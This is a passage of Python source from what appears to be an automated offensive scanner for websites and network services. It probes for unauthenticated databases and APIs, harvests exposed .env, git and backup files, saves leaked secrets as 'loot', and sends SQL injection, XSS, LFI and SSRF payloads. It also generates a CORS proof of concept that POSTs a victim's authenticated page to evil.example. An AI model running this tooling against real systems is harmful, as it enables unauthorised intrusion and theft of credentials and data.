            if b and re.search(rx, b, re.I):
                out.append({"kind": "finding", "sev": sev, "cwe": "CWE-1104",
                            "title": f"{cve}: {desc}", "detail": f"port {p}",
                            "url": f"{host}:{p}", "evidence": b[:300], "conf": 0.78})
    ctx.log(f"portscan: {len(found)} open / {len(ports)} probed")
    return out


def fb_portscan_fast(ctx, target):
    return fb_portscan(ctx, target, top=True)


def fb_bannergrab(ctx, target):
    host = ctx.host(target)
    ip = doh_resolve_host(host) or host
    out = []
    for p in (ctx.open_ports or [])[:20]:
        b = _banner(ip, p, b"HEAD / HTTP/1.0\r\n\r\n" if p in (80, 8080, 8000, 8888) else b"")
        if not b:
            continue
        out.append({"kind": "info", "title": f"banner {p}", "evidence": b[:220],
                    "url": f"{host}:{p}"})
        for rx, sev, cve, desc in CVE_SIG:
            if re.search(rx, b, re.I):
                out.append({"kind": "finding", "sev": sev, "cwe": "CWE-1104",
                            "title": f"{cve}: {desc}", "url": f"{host}:{p}",
                            "evidence": b[:300], "conf": 0.8})
    return out


def fb_svc_check(ctx, target):
    """Direct data-service probes: redis, mongo, elastic, memcached, docker, k8s."""
    host = ctx.host(target)
    ip = doh_resolve_host(host) or host
    out = []
    probes = [(6379, b"INFO\r\n", ("redis_version",), "Redis"),
              (11211, b"stats\r\n", ("STAT ",), "Memcached"),
              (9200, b"GET / HTTP/1.0\r\n\r\n", ("cluster_name", "you know, for search"), "Elasticsearch"),
              (2375, b"GET /version HTTP/1.0\r\n\r\n", ("ApiVersion", "Docker"), "Docker API"),
              (10250, b"GET /pods HTTP/1.0\r\n\r\n", ("items", "kind"), "Kubelet"),
              (8500, b"GET /v1/status/leader HTTP/1.0\r\n\r\n", ("leader", '"'), "Consul"),
              (5984, b"GET / HTTP/1.0\r\n\r\n", ("couchdb", "welcome"), "CouchDB"),
              (15672, b"GET /api/overview HTTP/1.0\r\n\r\n", ("rabbitmq_version",), "RabbitMQ Mgmt")]
    for port, req, sigs, label in probes:
        if _stop(ctx):
            break
        d = _banner(ip, port, req, timeout=4)
        if d and any(s.lower() in d.lower() for s in sigs):
            out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-306",
                        "title": f"{label} unauthenticated on {port}",
                        "url": f"{host}:{port}", "evidence": d[:600],
                        "conf": 0.97, "chain": "svc_pivot",
                        "poc": f"curl -sk http://{host}:{port}/"})
            ctx.loot("service", label, f"{host}:{port}")
    d = _banner(ip, 27017, timeout=4)
    if d and ("isWritablePrimary" in d or "ismaster" in d.lower() or "ok" in d.lower()):
        out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-306",
                    "title": "MongoDB unauthenticated on 27017", "url": f"{host}:27017",
                    "evidence": d[:400], "conf": 0.95, "chain": "svc_pivot"})
    d = _banner(ip, 21, b"USER anonymous\r\nPASS anon@x\r\n", timeout=4)
    if "230" in d:
        out.append({"kind": "finding", "sev": "high", "cwe": "CWE-287",
                    "title": "Anonymous FTP login", "url": f"{host}:21",
                    "evidence": d[:200], "conf": 0.99,
                    "poc": f"ftp {host}  # anonymous"})
    return out


def fb_internetdb(ctx, target):
    ip = doh_resolve_host(ctx.host(target)) or ctx.host(target)
    d = fetch(f"https://internetdb.shodan.io/{ip}", ttl=3600).json() or {}
    out = []
    for p in (d.get("ports") or [])[:80]:
        out.append({"kind": "port", "port": int(p), "proto": "tcp", "banner": "internetdb"})
    for hn in (d.get("hostnames") or [])[:25]:
        out.append({"kind": "host", "host": hn, "ip": ip})
    for cve in (d.get("vulns") or [])[:30]:
        out.append({"kind": "finding", "sev": "high", "cwe": "CWE-1104",
                    "title": f"Known CVE: {cve}", "detail": "internetdb", "url": ip,
                    "conf": 0.85})
    for cpe in (d.get("cpes") or [])[:20]:
        out.append({"kind": "info", "title": "cpe", "detail": cpe, "url": ip})
    if d.get("tags"):
        out.append({"kind": "info", "title": "shodan tags", "detail": ", ".join(d["tags"]),
                    "url": ip})
    return out


def fb_asn_lookup(ctx, target):
    ip = doh_resolve_host(ctx.host(target)) or ctx.host(target)
    d = fetch(f"https://ipinfo.io/{ip}/json", ttl=86400).json() or {}
    out = []
    for k in ("org", "asn", "country", "city", "hostname", "timezone"):
        if d.get(k):
            out.append({"kind": "info", "title": f"ip {k}", "detail": str(d[k]), "url": ip})
    return out


# ============================================================ http fingerprint
def fb_httpprobe(ctx, target):
    url = _b(ctx)
    r = http(ctx, url)
    out = []
    if not r.live:
        return [{"kind": "info", "title": "host unreachable", "detail": r.err or "no response",
                 "url": url}]
    srv = r.header("server")
    if srv:
        out.append({"kind": "info", "title": "Server banner", "detail": srv,
                    "evidence": srv, "cwe": "CWE-200"})
        for rx, sev, cve, desc in CVE_SIG:
            if re.search(rx, srv, re.I):
                out.append({"kind": "finding", "sev": sev, "cwe": "CWE-1104",
                            "title": f"{cve}: {desc}", "evidence": srv, "conf": 0.8})
    for h in INTERESTING_HDRS:
        if r.header(h):
            out.append({"kind": "info", "title": f"header {h}", "detail": r.header(h),
                        "evidence": f"{h}: {r.header(h)}"})
    body = r.text[:250_000]
    low = body.lower()
    tech = {"wp-content": "WordPress", "wp-includes": "WordPress", "drupal": "Drupal",
            "joomla": "Joomla", "_next": "Next.js", "laravel": "Laravel", "__nuxt": "Nuxt",
            "react": "React", "vue": "Vue", "angular": "Angular", "shopify": "Shopify",
            "magento": "Magento", "graphql": "GraphQL", "swagger": "Swagger",
            "phpmyadmin": "phpMyAdmin", "jenkins": "Jenkins", "grafana": "Grafana",
            "kibana": "Kibana", "sailpoint": "SailPoint", "aspnet": "ASP.NET",
            "jsessionid": "Java", "phpsessid": "PHP", "django": "Django"}
    hits = sorted({v for k, v in tech.items() if k in low})
    if hits:
        ctx.tech.update(h.lower() for h in hits)
        out.append({"kind": "info", "title": "Tech fingerprint", "detail": ", ".join(hits)})
    title = re.search(r"<title[^>]*>([^<]{1,120})", body, re.I)
    if title:
        out.append({"kind": "info", "title": "page title", "detail": title.group(1).strip()})
    gen = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']([^"\']+)', body, re.I)
    if gen:
        out.append({"kind": "info", "title": "generator meta", "detail": gen.group(1),
                    "cwe": "CWE-200"})
    out += fb_secrets_scan(ctx, url)
    return out


def fb_techprobe(ctx, target):
    return fb_httpprobe(ctx, target)


def fb_wafprobe(ctx, target):
    r = http(ctx, _b(ctx))
    blob = (r.hdr_text() + " " + r.text[:4000]).lower()
    out = []
    for name, sigs in WAF_SIGS.items():
        if any(s in blob for s in sigs):
            ctx.waf = name
            out.append({"kind": "info", "title": f"WAF: {name}", "detail": "evasion armed",
                        "evidence": name})
            break
    if r.blocked:
        out.append({"kind": "info", "title": "response looks filtered",
                    "detail": f"HTTP {r.status}", "evidence": r.text[:200]})
    return out


def fb_cveprobe(ctx, target):
    url = _b(ctx)
    r = http(ctx, url)
    blob = r.header("server") + " " + (r.text or "")[:6000] + " " + r.hdr_text()
    out = []
    for rx, sev, cve, desc in CVE_SIG:
        m = re.search(rx, blob, re.I)
        if m:
            out.append({"kind": "finding", "sev": sev, "cwe": "CWE-1104",
                        "title": f"{cve}: {desc}", "evidence": m.group(0), "conf": 0.7,
                        "url": url})
    return out


def fb_cveprobe_active(ctx, target):
    """Active CVE probes from CVE_PROBES table."""
    root = _b(ctx)
    host = ctx.host(target)
    out = []
    for pr in CVE_PROBES:
        if _stop(ctx):
            break
        url = root + pr["path"]
        hdr = {}
        body = None
        if pr.get("header"):
            hdr[pr["header"][0]] = pr["header"][1].replace("COLLAB", ctx.mission.collab or "evil.example")
        if pr.get("body"):
            body = pr["body"].replace("COLLAB", ctx.mission.collab or "evil.example")
        r = ctx.mission.net.request(url, pr["method"], body=body, headers=hdr, timeout=14)
        if not r.live or r.blocked:
            continue
        if pr["match"] == ".*":
            if r.status in (200, 201, 302, 500):
                out.append({"kind": "finding", "sev": pr["sev"], "cwe": pr["cwe"],
                            "title": f"{pr['id']}: {pr['desc']}", "url": url,
                            "evidence": (r.text or "")[:300], "conf": 0.55,
                            "poc": r.curl()})
            continue
        if re.search(pr["match"], r.text or "", re.I):
            out.append({"kind": "finding", "sev": pr["sev"], "cwe": pr["cwe"],
                        "title": f"{pr['id']}: {pr['desc']}", "url": url,
                        "evidence": (r.text or "")[:600], "conf": 0.92, "poc": r.curl(),
                        "chain": "rce_shell" if pr["sev"] == "critical" else ""})
            ctx.loot("cve", pr["id"], url)
    return out


# ============================================================ files / leaks
def fb_secrets_scan(ctx, target):
    r = http(ctx, target, timeout=18)
    out = []
    for rx, sev, name, cwe in SECRET_RULES:
        hits = rx.findall(r.text or "")[:5]
        if hits:
            out.append({"kind": "finding", "sev": sev, "cwe": cwe,
                        "title": f"Secret in page: {name}", "detail": f"{len(hits)} hit(s)",
                        "url": target, "evidence": "\n".join(map(str, hits))[:600],
                        "conf": 0.85, "chain": "secret_reuse"})
    for s in high_entropy_strings(r.text or "", cap=12):
        if not any(s[:24] in str(h) for _, _, _, _ in SECRET_RULES for h in [s]):
            out.append({"kind": "info", "title": "high-entropy string", "detail": s[:80],
                        "url": target, "conf": 0.5})
    return out


def fb_robots_read(ctx, target):
    root = _b(ctx)
    out = []
    for p in ("/robots.txt", "/sitemap.xml", "/.well-known/security.txt"):
        r = http(ctx, root + p, timeout=8)
        if r.status == 200 and len(r.text) > 12:
            out.append({"kind": "finding", "sev": "low", "cwe": "CWE-200",
                        "title": f"sensitive file: {p}", "url": root + p,
                        "evidence": r.text[:900], "poc": r.curl(), "conf": 0.9})
            for m in re.finditer(r"^Disallow:\s*(\S+)", r.text, re.M):
                out.append({"kind": "path", "url": root + m.group(1), "status": 0,
                            "len": 0})
    return out


def fb_sitemap_read(ctx, target):
    root = _b(ctx)
    r = http(ctx, root + "/sitemap.xml", timeout=10)
    locs = re.findall(r"<loc>([^<]+)</loc>", r.text or "")[:80]
    out = [{"kind": "info", "title": "sitemap url", "detail": u, "url": u} for u in locs]
    for u in locs:
        ctx.mission.surface.add(host_of(u))
    return out


def fb_securitytxt(ctx, target):
    root = _b(ctx)
    r = http(ctx, root + "/.well-known/security.txt", timeout=8)
    if r.status != 200:
        return []
    return [{"kind": "info", "title": "security.txt", "detail": r.text[:400],
             "url": root + "/.well-known/security.txt", "evidence": r.text[:900]}]


def fb_env(ctx, target):
    root = _b(ctx)
    out = []
    for p in (".env", ".env.local", ".env.prod", ".env.production", ".env.backup",
              ".env.dev", ".env.example", ".env.staging"):
        r = http(ctx, f"{root}/{p}", timeout=8)
        if r.status == 200 and "=" in r.text and len(r.text) > 25:
            out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-538",
                        "title": f"Environment file exposed: {p}", "url": f"{root}/{p}",
                        "evidence": r.text[:900], "conf": 0.97, "poc": r.curl(),
                        "chain": "cloud_keys"})
            ctx.save("env_" + slug(p), r.text[:120000])
            for rx, sev, name, cwe in SECRET_RULES:
                for hit in rx.findall(r.text)[:4]:
                    out.append({"kind": "finding", "sev": sev, "cwe": cwe,
                                "title": f"Secret in {p}: {name}", "detail": str(hit)[:90],
                                "url": f"{root}/{p}", "conf": 0.95})
    return out


def fb_git(ctx, target):
    root = _b(ctx)
    head = http(ctx, root + "/.git/HEAD", timeout=8)
    if head.status != 200 or "ref:" not in head.text:
        return []
    out = [{"kind": "finding", "sev": "high", "cwe": "CWE-538",
            "title": "Git repository exposed", "url": root + "/.git/HEAD",
            "evidence": head.text[:200], "conf": 0.99, "chain": "git_dump",
            "poc": f"git-dumper {root}/.git out/"}]
    return out


def fb_backup_hunt(ctx, target):
    root = _b(ctx)
    out = []
    names = ["index.php", "config.php", "app.js", "web.config", "composer.json", ".env",
             "db.php", "wp-config.php", "settings.py", "application.yml", "backup",
             "site", "www", "db", "database", "dump", "data", "admin", "api"]
    for s in names:
        if _stop(ctx):
            break
        for e in BACKUP_EXT:
            u = f"{root}/{s}{e}"
            r = http(ctx, u, timeout=6)
            if r.status == 200 and len(r.body) > 40:
                low = r.text.lower()
                sev = "high" if any(k in low for k in ("password", "secret", "db_",
                                                       "define(", "db_pass")) else "medium"
                out.append({"kind": "finding", "sev": sev, "cwe": "CWE-538",
                            "title": f"Backup/config file: {s}{e}", "url": u,
                            "detail": f"{len(r.body)} bytes", "evidence": r.text[:700],
                            "conf": 0.9, "poc": r.curl()})
                ctx.save("backup_" + slug(s + e), r.text[:120000])
                break
    return out


def fb_debug_hunt(ctx, target):
    root = _b(ctx)
    out = []
    for p in DEEP_PATHS:
        if _stop(ctx):
            break
        r = http(ctx, f"{root}/{p.lstrip('/')}", timeout=7)
        if r.status not in (200, 401, 403):
            continue
        if r.status == 200 and len(r.body) < 24:
            continue
        sev = "high" if any(k in p for k in ("heapdump", "id_rsa", "dump.sql", ".git/config",
                                            ".env", "credentials", "kubeconfig", "web.xml")) \
            else "low"
        out.append({"kind": "finding", "sev": sev, "cwe": "CWE-200",
                    "title": f"Debug/leak path: /{p}", "url": f"{root}/{p.lstrip('/')}",
                    "detail": f"HTTP {r.status}", "evidence": r.text[:500], "conf": 0.85,
                    "poc": r.curl()})
        ctx.save("leak_" + slug(p), r.text[:150000])
    return out


def fb_dirbrute(ctx, target):
    url = _b(ctx)
    words = ctx.words("paths")[:1200 if IS_ANDROID else 2000]
    soft = Soft404(ctx.mission.net, url).learn()
    out, seen = [], set()
    lock = threading.Lock()

    def probe(w):
        if _stop(ctx):
            return
        u = f"{url}/{w.lstrip('/')}"
        r = http(ctx, u, timeout=8)
        if not exists(r, soft):
            return
        with lock:
            if u in seen:
                return
            seen.add(u)
            out.append({"kind": "path", "url": u, "status": r.status, "len": len(r.body)})
            if r.status in (200, 401, 403) and len(r.body) > 200:
                for rx, sev, cve, desc in CVE_SIG:
                    if re.search(rx, r.text[:4000], re.I):
                        out.append({"kind": "finding", "sev": sev, "cwe": "CWE-1104",
                                    "title": f"{cve}: {desc} @ {w}", "url": u, "conf": 0.7})
    with ThreadPoolExecutor(max_workers=ctx.conc) as ex:
        list(ex.map(probe, words))
    ctx.log(f"dirbrute: {len(out)} hits / {len(words)} words")
    return out


def fb_admin(ctx, target):
    root = _b(ctx)
    out = []
    for p in ADMIN_PANELS:
        if _stop(ctx):
            break
        u = f"{root}/{p}"
        r = http(ctx, u, timeout=7)
        if r.status in (200, 401, 403):
            out.append({"kind": "finding", "sev": "low", "cwe": "CWE-200",
                        "title": f"Admin surface: /{p}", "url": u,
                        "detail": f"HTTP {r.status}", "evidence": r.text[:300],
                        "conf": 0.85, "poc": r.curl()})
            if r.status == 200 and looks_login(r.text):
                ctx.mission.check_login(u, r.text)
    return out


def fb_login_find(ctx, target):
    root = _b(ctx)
    for p in ("login", "admin", "signin", "sign-in", "auth/login", "admin/login",
              "user/login", "account/login", "wp-login.php", "administrator", "portal"):
        if _stop(ctx) or getattr(ctx.mission, "_login_offered", False):
            return []
        r = http(ctx, f"{root}/{p}", timeout=8)
        if r.status == 200 and looks_login(r.text):
            ctx.mission.check_login(f"{root}/{p}", r.text)
            return [{"kind": "info", "title": "login page located",
                     "url": f"{root}/{p}", "conf": 0.9}]
    ctx.mission.check_login(root)
    return []


def fb_apidocs(ctx, target):
    root = _b(ctx)
    out = []
    for p in ("swagger.json", "openapi.json", "v2/api-docs", "v3/api-docs", "api-docs",
              "swagger/v1/swagger.json", "api/swagger.json", "api/openapi.json"):
        r = http(ctx, f"{root}/{p}", timeout=8)
        if r.status == 200 and ("paths" in r.text or "swagger" in r.text.lower()
                                or "openapi" in r.text.lower()):
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-200",
                        "title": f"API spec exposed: /{p}", "url": f"{root}/{p}",
                        "evidence": r.text[:600], "conf": 0.92, "poc": r.curl()})
            ctx.save("apispec_" + slug(p), r.text[:200000])
            try:
                spec = r.json() or {}
                for path, ops in (spec.get("paths") or {}).items():
                    for meth in ops:
                        out.append({"kind": "path", "url": root + path, "status": 0,
                                    "len": 0, "method": meth.upper()})
            except Exception:
                pass
    return out


def fb_api_enum(ctx, target):
    return fb_apidocs(ctx, target) + fb_graphql(ctx, target)


# ============================================================ JS
def fb_jsmine(ctx, target):
    return fb_jsdeep(ctx, target)


def fb_jsdeep(ctx, target):
    body = http(ctx, target).text or ""
    srcs = list(extract_js(body, target))[:20]
    eps, secs, sinks, lock = set(), [], set(), threading.Lock()
    low_body = body.lower()
    for s in ("innerhtml", "document.write", "eval(", "location.hash", "postmessage",
              "dangerouslysetinnerhtml", "v-html", "insertadjacenthtml"):
        if s in low_body:
            sinks.add(s)

    def one(u):
        js = http(ctx, u, timeout=10).text or ""
        if not js:
            return
        with lock:
            eps.update(extract_paths(js))
        for rx, sev, name, cwe in SECRET_RULES:
            for hit in rx.findall(js)[:3]:
                secs.append((sev, name, cwe, str(hit)[:90], u))
        for s in XSS_SINKS:
            if s in js.lower():
                with lock:
                    sinks.add(s)
    with ThreadPoolExecutor(max_workers=6) as ex:
        list(ex.map(one, srcs))
    out = []
    if eps:
        out.append({"kind": "finding", "sev": "low", "cwe": "CWE-200",
                    "title": "Endpoints discovered in JS", "detail": f"{len(eps)} unique",
                    "url": target, "evidence": "\n".join(sorted(eps)[:40])[:1800],
                    "conf": 0.8})
        for p in list(eps)[:60]:
            out.append({"kind": "path", "url": urllib.parse.urljoin(target, p),
                        "status": 0, "len": 0})
    seen = set()
    for sev, name, cwe, hit, u in secs:
        k = (name, hit)
        if k in seen:
            continue
        seen.add(k)
        out.append({"kind": "finding", "sev": sev, "cwe": cwe,
                    "title": f"Secret in JS: {name}", "detail": hit, "url": u,
                    "conf": 0.85, "chain": "secret_reuse"})
    if sinks:
        out.append({"kind": "info", "title": "DOM XSS sinks present",
                    "detail": ", ".join(sorted(sinks)), "url": target, "conf": 0.6})
    ctx.log(f"jsdeep: {len(srcs)} files, {len(eps)} endpoints, {len(seen)} secrets")
    return out


def fb_sourcemap(ctx, target):
    out = []
    for u in list(extract_js(http(ctx, target).text or "", target))[:10]:
        r = http(ctx, u + ".map", timeout=8)
        if r.status == 200 and '"sources"' in r.text:
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-540",
                        "title": "Source map exposed", "url": u + ".map",
                        "evidence": r.text[:300], "conf": 0.9})
    return out


# ============================================================ headers / policy
def fb_headers(ctx, target):
    r = ctx.mission.sreq(target)
    out = []
    for h in INTERESTING_HDRS:
        if r.header(h):
            out.append({"kind": "info", "title": f"Header leak: {h}",
                        "detail": r.header(h), "url": target,
                        "evidence": f"{h}: {r.header(h)}", "conf": 0.9})
    fh = host_of(r.url)
    if fh and fh != host_of(target):
        out.append({"kind": "info", "title": f"Redirects to {fh}",
                    "detail": f"{target} -> {r.url}", "url": target, "conf": 0.9})
    return out


def fb_audit(ctx, target):
    r = ctx.mission.sreq(target, timeout=15)
    score, notes = 0, []
    for h, w in (("strict-transport-security", 10), ("content-security-policy", 16),
                 ("x-content-type-options", 8), ("x-frame-options", 8),
                 ("referrer-policy", 5), ("permissions-policy", 5),
                 ("cross-origin-opener-policy", 4), ("cross-origin-resource-policy", 4)):
        if not r.header(h):
            score += w
            notes.append(f"missing {h}")
    if r.header("server"):
        score += 5
        notes.append(f"server banner: {r.header('server')}")
    if r.header("x-powered-by"):
        score += 5
        notes.append(f"x-powered-by: {r.header('x-powered-by')}")
    for sc in r.all_headers("set-cookie"):
        low = str(sc).lower()
        for flag, w in (("httponly", 8), ("secure", 8), ("samesite", 5)):
            if flag not in low:
                score += w
                notes.append(f"cookie missing {flag}")
    grade = "A" if score < 15 else "B" if score < 32 else "C" if score < 52 \
        else "D" if score < 72 else "F"
    sev = "high" if grade in ("D", "F") else "medium" if grade == "C" else "low"
    out = [{"kind": "finding", "sev": sev, "cwe": "CWE-693",
            "title": f"Security posture grade {grade}", "detail": f"score {score}",
            "url": target, "evidence": "\n".join(notes), "conf": 0.85}]
    if not r.header("x-frame-options") and not r.header("content-security-policy"):
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-1021",
                    "title": "Clickjacking: no frame protection", "url": target,
                    "conf": 0.9,
                    "poc": f"<iframe src='{target}' width=900 height=600></iframe>"})
    csp = r.header("content-security-policy")
    if csp:
        weak = [w for w in ("unsafe-inline", "unsafe-eval", "*", "data:", "http:") if w in csp]
        if weak:
            out.append({"kind": "finding", "sev": "low", "cwe": "CWE-693",
                        "title": "Weak CSP directives", "detail": ", ".join(weak),
                        "url": target, "evidence": csp[:300], "conf": 0.7})
    return out


# ---- FIX: PLAN mein "clickjack" tha magar handler maujood nahi tha ----
def fb_clickjack(ctx, target):
    r = http(ctx, target, timeout=12)
    out = []
    xfo, csp = r.header("x-frame-options"), r.header("content-security-policy")
    if not xfo and not csp:
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-1021",
                    "title": "Clickjacking: no frame protection", "url": target,
                    "conf": 0.9,
                    "poc": f"<iframe src='{target}' width=900 height=600></iframe>"})
    if not csp:
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-693",
                    "title": "No Content-Security-Policy", "url": target, "conf": 0.85})
    else:
        weak = [w for w in ("unsafe-inline", "unsafe-eval", "*", "data:") if w in csp]
        if weak:
            out.append({"kind": "finding", "sev": "low", "cwe": "CWE-693",
                        "title": "Weak CSP directives", "detail": ", ".join(weak),
                        "url": target, "evidence": csp[:300], "conf": 0.7})
    return out


def fb_methods(ctx, target):
    r = ctx.mission.net.options(target)
    allow = r.header("allow") or r.header("access-control-allow-methods")
    if not allow:
        return []
    risky = [m for m in ("PUT", "DELETE", "TRACE", "PATCH", "CONNECT") if m in allow.upper()]
    if not risky:
        return [{"kind": "info", "title": "OPTIONS allow", "detail": allow, "url": target}]
    return [{"kind": "finding", "sev": "low", "cwe": "CWE-650",
             "title": "Risky HTTP methods enabled", "detail": allow, "url": target,
             "evidence": allow, "conf": 0.8}]


def fb_cors(ctx, target):
    out = []
    for origin in ("https://evil.example", "null", f"https://evil{host_of(target)}"):
        r = ctx.mission.net.get(target, headers={"Origin": origin}, timeout=10)
        acao = r.header("access-control-allow-origin")
        acac = r.header("access-control-allow-credentials")
        if not acao:
            continue
        reflected = acao.strip() == origin or (origin == "null" and acao == "null")
        if reflected or acao == "*":
            creds = acac.lower() == "true"
            sev = "high" if reflected and creds else ("medium" if reflected else "low")
            poc = (f"<script>fetch('{target}',{{credentials:'include'}}).then(r=>r.text())"
                   f".then(t=>fetch('https://evil.example/u',{{method:'POST',body:t}}))</script>")
            out.append({"kind": "finding", "sev": sev, "cwe": "CWE-942",
                        "title": f"CORS misconfig (origin {origin})",
                        "detail": f"ACAO={acao} ACAC={acac}", "url": target,
                        "evidence": f"ACAO: {acao}\nACAC: {acac}", "conf": 0.9,
                        "chain": "cors_poc", "poc": poc})
            break
    return out


def fb_redirect(ctx, target):
    root = _b(ctx)
    cands = extract_params(target) + REDIR_NAMES
    seen = set()
    for p in dict.fromkeys(cands):
        if p in seen or _stop(ctx):
            continue
        seen.add(p)
        for pl in REDIR_P:
            u = set_param(target, p, pl) if p in extract_params(target) \
                else f"{root}?{urllib.parse.urlencode({p: pl})}"
            r = ctx.mission.net.get(u, timeout=8)
            loc = r.header("location") or ""
            if "evil.example" in loc or "evil.example" in (r.url or "") or \
                    "evil.example" in r.text[:1500]:
                return [{"kind": "finding", "sev": "medium", "cwe": "CWE-601",
                         "title": f"Open redirect: {p}", "detail": pl, "url": u,
                         "evidence": (loc or r.url)[:200], "conf": 0.88,
                         "chain": "redirect_oauth", "poc": f"curl -sk '{u}'"}]
    return []


# ============================================================ injection
def _targets(ctx, target):
    """Build (url, param, method, fields, is_form) tuples from params + forms."""
    out = [(target, p, "GET", None, False) for p in extract_params(target)]
    try:
        body = ctx.mission.sreq(target, timeout=14).text
    except Exception:
        body = ""
    for f in extract_forms(body, target)[:8]:
        for field in f["fields"][:5]:
            out.append((f["url"], field, f["method"], f["fields"], True))
    return out


def _send(ctx, u, p, meth, fields, payload, headers=None, ct="form"):
    h = dict(headers or {})
    if meth == "GET":
        return ctx.mission.net.get(set_param(u, p, payload), headers=h, timeout=14)
    data = {f: "test" for f in (fields or [p])}
    data[p] = payload
    h.update(ct_headers(ct))
    return ctx.mission.net.request(u, meth, body=form_body(data), headers=h, timeout=14)


def fb_sqli(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:10]:
        if _stop(ctx):
            return []
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for pl in ("'", '"', "')-- -", "' AND 1=1-- -", "' OR '1'='1"):
            d = base.probe(pl)
            if d.sqli_error():
                db = detect_dbms(d.body)
                return [{"kind": "finding", "sev": "high", "cwe": "CWE-89",
                         "title": f"SQL injection (error): {p}", "url": u,
                         "detail": f"payload {pl!r} {('· DBMS ' + db) if db else ''}",
                         "evidence": d.body[:600], "conf": 0.95, "chain": "sql_dump",
                         "poc": f"sqlmap -u '{set_param(u, p, pl)}' --batch --dbs"}]
        for t, f in SQL_BOOL_PAIRS:
            dt, df = base.probe(t), base.probe(f)
            if dt.sqli_bool(df):
                return [{"kind": "finding", "sev": "high", "cwe": "CWE-89",
                         "title": f"Blind boolean SQLi: {p}", "url": u,
                         "detail": f"TRUE={t!r} FALSE={f!r} · {dt.describe()}",
                         "evidence": dt.body[:400], "conf": 0.86, "chain": "sql_dump"}]
        for pl in SQL_TIME_P:
            d = base.probe(pl)
            if d.sqli_time(4.5):
                return [{"kind": "finding", "sev": "critical", "cwe": "CWE-89",
                         "title": f"Blind time-based SQLi: {p}", "url": u, "detail": pl,
                         "evidence": f"Δt {d.time_delta:.1f}s (base {base.time:.1f}s)",
                         "conf": 0.93, "chain": "sql_dump"}]
    return []


def fb_sqli_deep(ctx, target):
    out = fb_sqli(ctx, target)
    if out:
        return out
    # union column discovery
    for u, p, meth, fields, _ in _targets(ctx, target)[:5]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for i in range(1, 8):
            pl = "' UNION SELECT " + ",".join(["NULL"] * i) + "-- -"
            d = base.probe(pl)
            if d.status == base.status and (d.sim or 0) > 0.6 and not d.err:
                return [{"kind": "finding", "sev": "high", "cwe": "CWE-89",
                         "title": f"SQLi UNION works ({i} cols): {p}", "url": u,
                         "detail": pl, "evidence": d.body[:500], "conf": 0.8,
                         "chain": "sql_dump"}]
    return []


def fb_xss(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:10]:
        if _stop(ctx):
            return []
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for pl in XSS_POLY + XSS_ATTR_D[:3] + XSS_JS[:2]:
            d = base.probe(pl)
            if d.reflected and d.xss():
                return [{"kind": "finding",
                         "sev": "high" if d.ctx in ("html", "attr-bare") else "medium",
                         "cwe": "CWE-79", "title": f"Reflected XSS ({d.ctx}): {p}",
                         "url": u, "detail": pl, "evidence": d.body[:700],
                         "conf": 0.92, "chain": "xss_session",
                         "poc": f"curl -sk '{set_param(u, p, urllib.parse.quote(pl))}'"}]
    return []


def fb_xss_deep(ctx, target):
    out = fb_xss(ctx, target)
    if out:
        return out
    for u, p, meth, fields, _ in _targets(ctx, target)[:6]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        for pl in XSS_BYPASS:
            d = base.probe(pl)
            if d.reflected and not d.escaped:
                return [{"kind": "finding", "sev": "medium", "cwe": "CWE-79",
                         "title": f"XSS (filter bypass): {p}", "url": u, "detail": pl,
                         "evidence": d.body[:600], "conf": 0.85, "chain": "xss_session"}]
    return []


def fb_lfi(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:8]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for pl in LFI_P:
            d = base.probe(pl)
            if d.lfi():
                ctx.save("lfi_" + slug(p), d.body[:80000])
                return [{"kind": "finding", "sev": "high", "cwe": "CWE-22",
                         "title": f"Local file inclusion: {p}", "url": u, "detail": pl,
                         "evidence": d.body[:700], "conf": 0.95, "chain": "log_poison",
                         "poc": f"curl -sk '{set_param(u, p, urllib.parse.quote(pl))}'"}]
    return []


def fb_lfi_deep(ctx, target):
    return fb_lfi(ctx, target)


def fb_ssrf(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:8]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for pl in SSRF_P:
            d = base.probe(pl)
            if d.ssrf():
                meta = "169.254" in pl or "metadata" in pl or "100.100" in pl
                return [{"kind": "finding", "sev": "critical" if meta else "high",
                         "cwe": "CWE-918",
                         "title": f"SSRF{' (cloud metadata)' if meta else ''}: {p}",
                         "url": u, "detail": pl, "evidence": d.body[:600], "conf": 0.9,
                         "chain": "ssrf_metadata",
                         "poc": f"curl -sk '{set_param(u, p, urllib.parse.quote(pl))}'"}]
    return []


def fb_ssrf_deep(ctx, target):
    out = fb_ssrf(ctx, target)
    if out:
        return out
    for u, p, meth, fields, _ in _targets(ctx, target)[:5]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        for ip in ip_variants("127.0.0.1")[:6]:
            d = base.probe(f"http://{ip}:80")
            if d.ssrf() or (d.sim_low and not d.block):
                return [{"kind": "finding", "sev": "medium", "cwe": "CWE-918",
                         "title": f"SSRF (IP variant): {p}", "url": u,
                         "detail": f"http://{ip}:80", "conf": 0.65}]
    return []


def fb_ssti(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:8]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for pl, want, engine in SSTI_MATRIX:
            d = base.probe(pl)
            if d.ssti(want):
